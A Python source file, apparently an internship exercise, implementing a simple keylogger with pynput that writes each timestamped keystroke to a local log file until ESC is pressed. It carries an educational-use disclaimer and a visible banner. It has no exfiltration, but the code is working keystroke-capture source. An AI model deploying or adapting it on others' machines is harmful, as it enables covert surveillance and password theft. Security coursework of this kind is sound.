# ============================================================
# PRODIGY INFOTECH - Cyber Security Internship
# Task-04: Simple Keylogger
# Author: Ashutosh Goswami
#
# ⚠️  DISCLAIMER: This keylogger is built strictly for
# educational purposes as part of the Prodigy InfoTech
# Cyber Security Internship. Usage on any system without
# explicit permission is illegal and unethical.
# ============================================================

from pynput import keyboard
from datetime import datetime
import os

# ── Configuration ────────────────────────────────────────────
LOG_FILE = "keylog.txt"
STOP_KEY = keyboard.Key.esc  # Press ESC to stop the keylogger


# ── Helper: Write to log file ────────────────────────────────
def write_log(text):
    """Appends a log entry with timestamp to the log file."""
    timestamp = datetime.now().strftime("[%Y-%m-%d %H:%M:%S]")
    with open(LOG_FILE, "a") as f:
        f.write(f"{timestamp} {text}\n")


# ── Key Press Handler ────────────────────────────────────────
def on_press(key):
    """Called every time a key is pressed."""
    try:
        # Regular character keys (a, b, 1, 2, !, @ etc.)
        write_log(f"Key Pressed: '{key.char}'")

    except AttributeError:
        # Special keys (Enter, Space, Shift, Ctrl etc.)
        write_log(f"Special Key: [{key}]")


# ── Key Release Handler ──────────────────────────────────────
def on_release(key):
    """Called every time a key is released. Stops on ESC."""
    if key == STOP_KEY:
        write_log("--- Keylogger Stopped ---\n")
        print("\n  [!] ESC pressed. Keylogger stopped.")
        print(f"  [+] Log saved to: {os.path.abspath(LOG_FILE)}")
        return False  # Returning False stops the listener


# ── Main ─────────────────────────────────────────────────────
def main():
    print("=" * 50)
    print("    SIMPLE KEYLOGGER - Prodigy InfoTech Task-04")
    print("=" * 50)
    print("\n  ⚠️  FOR EDUCATIONAL USE ONLY")
    print(f"  Logging keystrokes to: {LOG_FILE}")
    print("  Press ESC to stop.\n")

    write_log("--- Keylogger Started ---")

    # Start listening to keyboard events
    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    ) as listener:
        listener.join()  # Keep running until ESC is pressed


if __name__ == "__main__":
    main()
